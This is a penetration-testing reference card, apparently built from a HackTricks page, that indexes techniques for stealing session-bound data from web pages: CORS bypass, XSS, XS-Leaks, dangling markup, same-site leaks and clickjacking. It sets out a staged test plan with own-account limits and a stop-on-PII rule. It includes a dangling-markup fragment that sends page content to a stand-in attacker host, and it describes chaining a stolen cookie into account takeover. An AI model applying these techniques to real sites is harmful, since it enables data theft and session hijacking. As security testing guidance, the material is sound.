# Stealing Sensitive Information from a Web Page

`pentesting-web/sensitive-information-exfiltration.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sensitive-information-exfiltration.md)

> Index of techniques for exfiltrating session-rendered sensitive data (cookies, account data, card details) from a web page, spanning CORS bypass, XSS, XS-Leaks, dangling markup, same-site leaks, and clickjacking.

## Fire when you see (fingerprints)
- A page renders session-dependent sensitive data (cookies, account info, credit-card / PII) based on the current authenticated session
- CORS misconfiguration allowing a malicious origin to read authenticated responses (reflected Access-Control-Allow-Origin with credentials)
- Reflected or stored input rendered without encoding (XSS primitive) in the sensitive origin
- HTML injection without script execution (dangling markup / scriptless injection surface)
- Attacker can influence a cross-origin response prefix (content-sniffing XS-Leak)
- Sensitive page lacks framing protections (no X-Frame-Options / CSP frame-ancestors) -> clickjacking


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a page renders session-dependent sensitive data (cookies, account info, card/PII, tokens) tied to the current authenticated session · *expect:* the logged-in response carries the sensitive fields; logged-out does not · *→* pass: P1 · fail: nothing session-sensitive to steal, stop.
- [P0.2] stand up a controlled attacker origin (your evil host / Collaborator) + a controlled victim account (the sensitive session is yours); proxy on; baseline the sensitive page's authenticated body AND its headers — `Access-Control-Allow-Origin`, `X-Frame-Options`, CSP `frame-ancestors`, `Content-Type`, `X-Content-Type-Options`.

**P1 · Surface mapping** (routing card — map which exfil primitive is available)
- [P1.1] inventory sensitive sinks: every authenticated page/endpoint that renders cookies, account data, card/PII or tokens. One line per sink.
- [P1.2] triage the available primitive per sink — readable cross-origin (CORS) · script injection (XSS) · response-prefix influence (content-sniffing XS-Leak) · HTML-injection-without-script (dangling markup) · same-origin HTML injection (SS-Leaks) · missing framing (clickjacking).

**P2 · Detection probes** (one per candidate primitive)
- [P2.1] *do:* replay the sensitive GET cross-origin with `Origin: https://evil.<you>` + credentials · *expect:* `Access-Control-Allow-Origin` reflects your origin AND `Access-Control-Allow-Credentials: true` = a malicious origin can read it · *→* CORS route (Related: cors-bypass).
- [P2.2] *do:* find reflected/stored input rendered unencoded in the sensitive origin · *expect:* an injected marker breaks context / executes · *→* direct-read route (Related: xss-cross-site-scripting, xss-information-exfiltration-payload).
- [P2.3] *trigger:* you can influence the response prefix · *do:* test content-sniffing — UTF-16 script parsing / `.ico` image-width leak · *expect:* cross-origin content inferred with NO XSS in target · *→* scriptless cross-origin route (Related: xs-search).
- [P2.4] *trigger:* script injection blocked · *do:* inject unterminated markup e.g. `<img src='//evil.<you>/?` that swallows following page bytes · *expect:* sensitive content lands on your host · *→* scriptless capture route (Related: dangling-markup, SS-Leaks).
- [P2.5] *do:* check `X-Frame-Options`/CSP `frame-ancestors` absent, then frame the sensitive page · *expect:* it renders framed · *→* interaction route (Related: clickjacking) · floor: PoC overlay against your OWN session only, never real users.

**P3 · Confirmation**
- [P3.1] *do:* from the attacker context, run the chosen primitive against YOUR victim session and recover one sensitive field — baseline (attacker origin, no primitive = no data) vs with-primitive · *expect:* unambiguous cross-origin/cross-context disclosure of the session datum · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* exfil exactly ONE sensitive field/record (your own victim account) to your controlled host · *expect:* the datum arrives off-origin · floor: stop-on-PII — one redacted record proves it, then stop.
- [P4.2] *do:* qualify the datum — if it is a session cookie/token, replay it once in your own session to show it authenticates; if account/card data, disclosure is already proven · *expect:* the credential authenticates / the field is confirmed sensitive · floor: single replay, no harvesting.

**P5 · Escalation & chaining**
- [P5.1] session cookie/token exfil → session hijack → ATO; pivot: the stolen credential replays into one authenticated action on your victim account.
- [P5.2] name the end-to-end route taken (CORS-read / XSS-read / XS-Leak / dangling-markup / clickjacking) — the sibling card owns the full ladder; this index card's ceiling is "sensitive data exfiltrated cross-context, one record."

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: sensitive-page baseline (headers + body), the primitive request (e.g. the cross-origin req with `Origin` + the reflecting `ACAO` response), the exfiltrated field on your attacker host (redacted), before/after for any session replay, raw req/resp + HAR/screenshot. Run the 8-gate. Severity = demonstrated ceiling (cookie→ATO = high/critical; static account-data read = per sensitivity) — do NOT inflate "page renders framed" into ATO without the interaction→impact proven.

**P7 · Write-back**
- record which primitive confirmed / refuted / blocked-by-control + evidence ref to this card and engagement memory; a refuted CORS/XSS angle narrows the next pass.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator, from the attacker origin/context, runs the one available exfil primitive against the operator's OWN victim session and recovers one session-bound sensitive field off-origin — baseline (attacker context, primitive absent → no data) vs with-primitive — confirmed against a logged-out control (no session → nothing to disclose). The signal is the sensitive datum arriving cross-context AND, if it is a session cookie/token, a single replay showing it authenticates to the operator's OWN account; "the page renders when framed" is NOT the signal (clickjacking needs the interaction→impact shown). This is a routing/index card — each route carries its sibling's deterministic oracle.
- **Success shapes (per routed primitive, sibling-owned):** CORS — a crafted `Origin` echoed in `Access-Control-Allow-Origin` WITH `Access-Control-Allow-Credentials: true` and B's body read in `responseText` cross-origin; XSS — a benign DOM marker EXECUTES in the sensitive origin and reads/exfils the datum (not that the payload appears in HTML); XS-Leak — a stable 1-bit content-sniffing oracle over ≥5 reps (UTF-16 script parsing, `.ico` image-width) distinguishing a known state of the operator's own account with NO XSS in the target; dangling markup — an unterminated `<img src='//evil.<you>/?…` swallows following page bytes to the operator host when scripting is blocked; clickjacking — missing `X-Frame-Options`/CSP `frame-ancestors` + the interaction on the operator's OWN session produces the sensitive action. A primitive being unavailable is a routing result, not a negative for the others.
- **Benign proof (floor):** the operator's OWN victim account; exfil exactly ONE sensitive field/record off-origin = proof, then STOP (stop-on-PII; one redacted record if any third-party PII appears); a single cookie/token replay to show it authenticates, no harvesting; clickjacking/XS-Leak PoC only against the operator's own session, throttled (no high-rate loop = no DoS), never real users.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: session cookie/token exfil → session hijack → ATO = High/Critical; static account/card/PII read = per sensitivity of the one record; a framing-only result with no interaction→impact = Low/Info. Scored at the disclosure actually demonstrated, never inflated from the primitive's mere presence.
- **Fallback:** clean deterministic oracle per routed primitive (CORS `responseText` read + negative controls · XSS DOM-exec · XS-Leak ≥5-rep 1-bit oracle · dangling-markup capture · clickjacking interaction) — the sibling card owns the full oracle; no LLM-judge needed for the disclosure itself.

**Dedup:** collapse-by-root-cause · key = each sensitive sink's disclosure flaw (the authenticated endpoint/page × the exfil primitive that reads it) — the confirmed finding adopts the routed sibling's dedup (CORS policy / missing-framing collapse-by-root-cause; XSS / XS-Leak per-input), so a shared flawed policy across endpoints collapses to one finding + a count (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Probe CORS: send cross-origin request with a malicious Origin and credentials, check whether sensitive response is readable
- Confirm XSS execution primitive in the target origin that can read and exfiltrate the displayed data
- Test XS-Leaks via content sniffing where response prefix is attacker-influenceable (UTF-16 script parsing, .ico image-width leaks)
- Test dangling-markup / scriptless HTML injection to capture page content when script injection is blocked
- Test same-site HTML injection to probe a different page via browser side channels (SS-Leaks)
- Check framing protection headers and build a clickjacking PoC overlay on the sensitive page


## Exploitation
- CORS bypass: malicious origin reads cross-origin authenticated responses
- XSS: injected JS reads and exfiltrates the sensitive information (see multi-channel XSS information-exfiltration payload)
- XS-Leaks via content sniffing: browser script/image parsing exposes cross-origin content without XSS in the target origin
- Dangling markup: injected HTML elements capture sensitive content when scripting is unavailable
- Same-site leaks: same-origin HTML injection probes a different page through side channels
- Clickjacking: trick the user into interacting with the sensitive page when framing protections are absent


## Escalation
- Exfiltration of session cookies -> session hijack / account takeover
- Exfiltration of account data or credit-card/PII -> fraud, full data disclosure


## Bypasses
- XS-Leaks and dangling-markup serve as scriptless fallbacks when XSS in the target origin is unavailable
- Content-sniffing XS-Leaks work cross-origin without any XSS in the target origin


## Notes
- This is a routing/index page: each technique has its own dedicated page linked below
- Choose technique by what primitive is available: XSS present -> direct read; no script -> dangling markup / XS-Leaks / SS-Leaks; readable cross-origin -> CORS bypass; interaction-based -> clickjacking


## Related
- cors-bypass
- xss-cross-site-scripting
- xss-cross-site-scripting/xss-information-exfiltration-payload
- xs-search (content-sniffing leaks: UTF-16 scripts, .ico image widths)
- dangling-markup-html-scriptless-injection
- dangling-markup same-site-leaks (SS-Leaks)
- clickjacking

